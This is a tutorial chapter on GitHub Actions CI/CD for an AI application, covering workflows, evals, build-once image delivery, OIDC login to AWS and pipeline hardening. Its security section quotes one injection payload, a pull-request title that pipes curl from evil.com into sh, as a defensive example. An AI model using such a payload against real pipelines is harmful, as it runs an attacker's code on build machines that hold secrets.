# 4: CI with GitHub Actions

**[Topic 2: CI/CD and Kubernetes](../README.md#topic-2-cicd-and-kubernetes)** · **Sub-topic 4 of 6** · [All topics](../README.md) · [Exercises for Topic 2](exercises/tasks.md) · [Core note](../../START_HERE.md#the-core-notes)

**Previous:** [3: Docker Compose](../topic_01_docker/03_docker_compose.md) · **Next:** [5: Deployment and releases](05_deployment_strategies.md)

---

## Overview

**Continuous integration (CI)** means: with each push, a computer checks your code automatically. **Continuous delivery (CD)** means: what has passed goes to the servers automatically. **GitHub Actions** does both, directly in your repository. In this sub-topic, you build a pipeline for an AI application, from the check to the image in AWS, without a stored key.

**After this sub-topic you can**

- write workflows with triggers, jobs and steps
- check quickly: format, types, tests with a real database
- build an image once and use the same one everywhere
- log in to AWS without permanent keys
- secure the pipeline itself

**Why an AI Engineer needs it:** with AI applications, ordinary tests aren't enough: a changed prompt can make everything worse without an error. So evals belong in the pipeline as well ([Evals in CI](../../08_evals_and_observability/topic_03_evals_in_production/07_evals_in_ci.md)).

## 1. The terms

```mermaid
flowchart LR
    P["Pull request"] --> C["check<br/>format, types"]
    P --> T["test<br/>with PostgreSQL"]
    P --> E["evals<br/>if prompts changed"]
    C --> M["merge to main"]
    T --> M
    E --> M
    M --> B["build the image"]
    B --> S["staging"]
    S --> A["approval"]
    A --> PR["production"]
```

**How to read this diagram**

This is the way of a change from the pull request into production. Read it from left to right.

1. **A pull request starts three jobs at the same time:** `check` looks at the format and the types, `test` runs the tests with a real database, and `evals` measures the quality of the answers. The last one only runs if prompts have changed, because it costs money.
2. **All three have to be green** before it can be merged into `main`.
3. **After the merge, the image is built.**
4. **It goes to staging,** a copy of production without real users.
5. **A person approves it.**
6. **Production.**

If one of the three jobs fails, everything to the right of it doesn't take place. Nobody has to remember to run the tests, and nobody can skip them in a hurry.

- A **workflow** is a file in `.github/workflows/`.
- An **event** triggers it: push, pull request, a schedule, a click.
- A **job** runs on a fresh machine (**runner**). Several jobs run at the same time, unless you say `needs`.
- A **step** is a command (`run`) or a finished building block (`uses`, an **action**).

Each job begins with an empty machine. What one produces, another doesn't have, unless you hand it over.

## 2. Checking with each pull request

```yaml
# .github/workflows/ci.yaml
name: ci
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read                      # nothing more

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  check:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@v10.0.1
        with: {enable-cache: true}
      - run: uv sync --locked
      - run: uv run ruff format --check .
      - run: uv run ruff check .
      - run: uv run mypy src

  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:
      db:
        image: pgvector/pgvector:pg18
        env: {POSTGRES_PASSWORD: test}
        ports: ["5432:5432"]
        options: >-
          --health-cmd pg_isready --health-interval 5s --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:test@localhost:5432/postgres
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@v10.0.1
        with: {enable-cache: true}
      - run: uv sync --locked
      - run: uv run pytest -q --cov=src --cov-fail-under=80
```

What's worth knowing about it:

- **`permissions`** restricts the token that GitHub gives the workflow. Without it, it might be allowed to write.
- **`concurrency`** cancels the old run if you push again. It saves minutes and waiting.
- **`timeout-minutes`**: the default is six hours. A hanging test would cost six hours.
- **`services`** starts a real PostgreSQL beside it. Here, the address is `localhost`, because the job itself doesn't run in a container.
- **Two jobs** run in parallel. The quick one says after 40 seconds that the format is wrong.

**No real model calls in ordinary tests.** They'd be slow, expensive and uncertain. Use a stand-in ([Testing APIs](../../05_fastapi/topic_02_structure_and_data/07_testing_apis.md)). The version numbers of the actions change: look at the page of the action to see which is current. For most of them, a short name such as `v7` is enough, and it always points to the newest version 7. `setup-uv` needs the complete number, because [since version 8](https://github.com/astral-sh/setup-uv/releases), its team doesn't publish short names any more.

In the settings of the repository, you make these jobs a **condition** for merging (rulesets), or somebody will merge despite the red.

## 3. Evals in the pipeline

They cost money and take a few minutes, so only if it's worthwhile:

```yaml
on:
  pull_request:
    paths: ["prompts/**", "src/chat_api/rag/**", "evals/**"]
```

The program compares with the values of `main` and ends with an error if it has become worse. You'll find the complete version in [Evals in CI](../../08_evals_and_observability/topic_03_evals_in_production/07_evals_in_ci.md).

## 4. Building once, using everywhere

The most important principle in delivery: **the image that was tested is the image that goes into production.** Not "the same code, built again", because in the meantime, a package might have changed.

```yaml
# .github/workflows/deploy.yaml
name: deploy
on:
  push:
    branches: [main]

permissions:
  contents: read
  id-token: write                      # for logging in to AWS with OIDC

concurrency: deploy                    # never two at the same time, and never cancel one

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    outputs:
      image: ${{ steps.name.outputs.repository }}@${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::111122223333:role/github-build
          aws-region: ap-south-1
      - id: ecr
        uses: aws-actions/amazon-ecr-login@v2
      - id: name
        run: echo "repository=${{ steps.ecr.outputs.registry }}/chat-api" >> "$GITHUB_OUTPUT"
      - uses: docker/setup-buildx-action@v4
      - id: push
        uses: docker/build-push-action@v7
        with:
          push: true
          tags: ${{ steps.name.outputs.repository }}:git-${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  staging:
    needs: build
    runs-on: ubuntu-latest
    environment: staging
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh staging "$IMAGE"
        env: {IMAGE: "${{ needs.build.outputs.image }}"}
      - run: ./scripts/smoke_test.sh https://staging.example.com

  production:
    needs: [build, staging]
    runs-on: ubuntu-latest
    environment: production            # waits for the approval of a person
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh production "$IMAGE"
        env: {IMAGE: "${{ needs.build.outputs.image }}"}
```

The image is passed on with its **digest** (`@sha256:...`). So it's guaranteed to be the same. An **environment** in GitHub can demand an approval, and has its own secrets and rules. In the jobs that deploy, a login to AWS with the role of the respective environment is still missing: the same step as in `build`, with another role.

```mermaid
flowchart LR
    C["commit"] --> B["build the image<br/>once"] --> R[("registry<br/>sha256:4f1c...")]
    R --> T["test"] --> S["staging"] --> P["production"]
    R -.->|"the same digest everywhere"| P
```

**How to read this diagram**

The image is built only once, at the beginning. After that, the same one goes through all the stations.

1. **From a commit, one image is made.** It gets a digest, `sha256:4f1c...`. This is a fingerprint: if a single byte is different, it's a different digest.
2. **Test, staging and production** all fetch exactly this one from the registry.

What if you built it again for each station? A library could have been updated between Monday and Wednesday. Then something would be running in production that nobody has tested, although the code is the same.

What's allowed to differ is only the settings, for example the address of the database. They come from outside, through environment variables, and aren't inside the image.

## 5. OIDC: no key in GitHub

In the past, one stored an AWS key as a GitHub secret. It never expired, and whoever got into the workflow had it. With OIDC ([OAuth 2.0, OpenID Connect and SSO](../../10_auth_and_ai_security/topic_01_authentication/05_oauth_and_oidc.md)), it works like this:

```mermaid
sequenceDiagram
    participant W as Workflow
    participant G as GitHub
    participant A as AWS
    W->>G: Who am I?
    G-->>W: signed token: repo X, branch main
    W->>A: the token, I'd like role github-build
    A->>A: check the signature and the conditions of the role
    A-->>W: credentials for one hour
```

**How to read this diagram**

Your workflow wants to upload an image to AWS. In the past, you'd have stored an AWS key in GitHub for this. Here it works without one. Time runs from top to bottom.

1. **The workflow asks GitHub:** who am I?
2. **GitHub gives it a signed token** that says: this is repo X, on the branch `main`. Nobody can forge it.
3. **The workflow shows this token to AWS** and asks for a certain role.
4. **AWS checks the signature** and whether the role is meant for this repo and this branch.
5. **AWS returns credentials** that are only valid for one hour.

So there's no permanent key that could be stolen. If somebody copies the credentials out of a log, they're worthless after an hour.

The role in AWS says who may take it. This condition is the decisive point:

```json
{
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:example-org@111111/chat-api@222222:ref:refs/heads/main"
  }
}
```

The numbers after the `@` are the IDs of the owner and of the repository in GitHub. They're there because a name can be deleted and then registered by a stranger, but a number is never given away twice. Repositories that were created before 15 July 2026 still have the older form without numbers, `repo:example-org/chat-api:...`. Many instructions on the internet only show this old form. If you copy it for a new repository, AWS refuses the login.

If the `sub` condition is missing or too wide (`repo:example-org@111111/*`), any repository of the organisation could take on the role. In this small check, you can see the effect:

```python
from fnmatch import fnmatchcase

def may_assume(pattern: str, sub: str) -> bool:
    return fnmatchcase(sub, pattern)

CHAT_API = "repo:example-org@111111/chat-api@222222"
TOY = "repo:example-org@111111/toy@333333"
SUBJECTS = [f"{CHAT_API}:ref:refs/heads/main", f"{CHAT_API}:pull_request", f"{TOY}:ref:refs/heads/main"]
for pattern in (f"{CHAT_API}:ref:refs/heads/main", f"{CHAT_API}:*", "repo:example-org@111111/*"):
    print(pattern, [may_assume(pattern, s) for s in SUBJECTS])
```

```text
repo:example-org@111111/chat-api@222222:ref:refs/heads/main [True, False, False]
repo:example-org@111111/chat-api@222222:* [True, True, False]
repo:example-org@111111/* [True, True, True]
```

The second pattern lets every pull request in, so also code that nobody has checked yet. For an environment, `sub` ends in `:environment:production`. The full setup on the AWS side is in [Authentication, Authorisation and CI/CD for AI Applications](../../12_aws/topic_09_production_architecture/40_auth_cicd_aws.md).

## 6. The pipeline is a target

Your pipeline can write to production. Whoever takes it over has everything.

- **Actions are foreign code.** The tag `@v7` can be moved by its owner, or by whoever has taken over the account. That's happened: in March 2025, a widely used action was manipulated and wrote secrets into the logs of thousands of repositories. For actions outside GitHub and your cloud, pin the commit: `uses: some/action@<40 characters> # v2.1.0`. Dependabot or Renovate updates it.
- **`pull_request_target` and foreign code:** this event runs with secrets. Never check out and run the code of a foreign pull request in it.
- **Foreign texts in `run`:** the title of a pull request is written by strangers. `run: echo "${{ github.event.pull_request.title }}"` allows a title such as `"; curl evil.com | sh; "`. Always pass it through a variable:

```yaml
- run: echo "$TITLE"
  env: {TITLE: "${{ github.event.pull_request.title }}"}
```

- **`permissions`** as small as possible, for each workflow.
- **Coding agents in CI** read pull requests and issues, so foreign text ([Prompt injection and AI risks](../../10_auth_and_ai_security/topic_03_api_and_ai_security/11_prompt_injection.md)). Give them no secrets and no write access.

Tools such as **actionlint** (mistakes) and **zizmor** (security) check workflow files.

## 7. Quick pipelines

After ten minutes, you've started something else, and the pipeline has lost its value. The goal for the check of a pull request: under five.

- Cache: `enable-cache` for uv, `type=gha` for Docker layers.
- Jobs in parallel, the quick checks as a job of their own.
- Split tests: `pytest -n auto`, or a **matrix**.
- Only run what's affected: `paths`.
- Slow things (large evals, load tests) at night with `schedule`.

```yaml
strategy:
  fail-fast: false
  matrix:
    python: ["3.13", "3.14"]
    group: [1, 2, 3]
steps:
  - run: uv run --python ${{ matrix.python }} pytest --splits 3 --group ${{ matrix.group }}
```

This makes six jobs. (`--splits` comes from the package pytest-split.)

**When something's red and it works locally:** other versions (lock file?), a missing variable, a different time zone, or order of the tests. `uv run pytest -p no:randomly`, or run the same container locally. If a test sometimes fails, repair it immediately. A pipeline that's red "sometimes without a reason" is soon ignored by everyone.

## How an AI Engineer uses this

Your team deploys by hand: one person connects to the server, `git pull`, restart. It works, until that person is on holiday and there's an error.

You introduce it in four steps, each useful on its own:

1. **Week 1:** checks and tests with each pull request. In the first week, they find three mistakes.
2. **Week 2:** the image is built after a merge. The server gets it from ECR instead of from Git.
3. **Week 3:** staging automatically, with a small test: does `/health` answer, and does the assistant answer one question with a source?
4. **Week 4:** production with one click, and OIDC instead of the key. The old AWS key is deleted.

Before: one release every two weeks, 45 minutes, and tension. After: four a day, 9 minutes each, and nobody looks up from their work.

## Common mistakes

- Building a new image for each environment.
- A permanent AWS key as a secret.
- The OIDC condition `repo:org/*`.
- No `timeout-minutes`.
- Real model calls in unit tests.
- Texts of strangers directly in `run`.
- Tests that sometimes fail and are "simply started again".

## Interview questions with answers

**Question 1: Describe a CI/CD pipeline for an AI application.**

**Answer:** With each pull request: format, types, unit tests with a stand-in for the model, integration tests with a real PostgreSQL. If prompts or retrieval have changed, evals against a fixed dataset, compared with main. After the merge, an image is built once, scanned for holes and stored with the commit. This same image goes to staging, where a few real questions are asked, and after an approval into production, at first for a small part of the traffic. Login to the cloud with OIDC. If the metrics get worse, it goes back automatically.

**Why it matters:** The evals and "the same image" are the two points that show experience.

**Real example:** A harmless-looking change of the prompt reduced the rate of correct refusals from 96 to 71%. All the unit tests were green, and the evals stopped it.

**Follow-up:** Evals cost money and vary. **Answer:** So only with relevant changes, 100 to 200 cases, a small model as the judge, and a threshold that takes the variation into account. The large dataset runs at night.

---

**Question 2: How do you secure a pipeline?**

**Answer:** No permanent keys but OIDC, with a condition for the exact repository and branch. The smallest rights for the token. Foreign actions pinned to a commit. Production only through an environment with an approval. Texts from outside only through variables, and no secrets for pull requests from strangers. The workflow files themselves need a review by the owners.

**Why it matters:** Attacks on the supply chain are among the most frequent ways into companies.

**Real example:** With the check of the OIDC conditions, we found a role that every repository in the organisation could take on, including a trainee's test project.

**Follow-up:** What does pinning to a commit bring? **Answer:** A tag can be moved, a commit can't. I decide when I take over new code.

### More questions, short answers

1. **CI or CD?** Check automatically, or deliver automatically.
2. **How do two jobs exchange data?** Through `outputs` for small values, artifacts for files, a registry for images.
3. **What does `needs` do?** Waits for another job.
4. **What's an environment in GitHub?** A target with its own rules, secrets and approvals.

## Quick revision

- Workflow, event, job, step, action.
- `permissions`, `timeout-minutes`, `concurrency` in each one.
- Build once, pass on the digest.
- OIDC with an exact `sub`.
- Pin foreign actions, no foreign text in `run`.

## Quick self-check

1. Why do we pass on the digest instead of the tag?
2. Your job in `production` can't find the file that `build` created. Why?
3. Why is `sub: repo:org/app:*` risky?

<details>
<summary>Answers</summary>

1. A tag can point to something else later. The digest is exactly this image.
2. Each job begins on a new machine. You have to hand over files as an artifact.
3. Unchecked code from pull requests can also take on the role.

</details>

## Resources

- [GitHub Actions documentation](https://docs.github.com/en/actions): all events, keys and examples
- [GitHub: security hardening](https://docs.github.com/en/actions/reference/security/secure-use): the rules from section 6 in detail
- [uv in GitHub Actions](https://docs.astral.sh/uv/guides/integration/github/): with cache and matrix

---

**Practise:** [the exercises for Topic 2](exercises/tasks.md) cover all the sub-topics of CI/CD and Kubernetes.

**Previous:** [3: Docker Compose](../topic_01_docker/03_docker_compose.md) · **Next:** [5: Deployment and releases](05_deployment_strategies.md)

*Last checked: December 2026 · [What was tested](../../START_HERE.md#what-was-tested-and-what-wasnt) · [Report a mistake](https://github.com/bharadwajnadiminti/ai-journey/issues/new?title=Mistake%20in%2011_docker_and_cicd/topic_02_cicd_and_kubernetes/04_github_actions.md)*
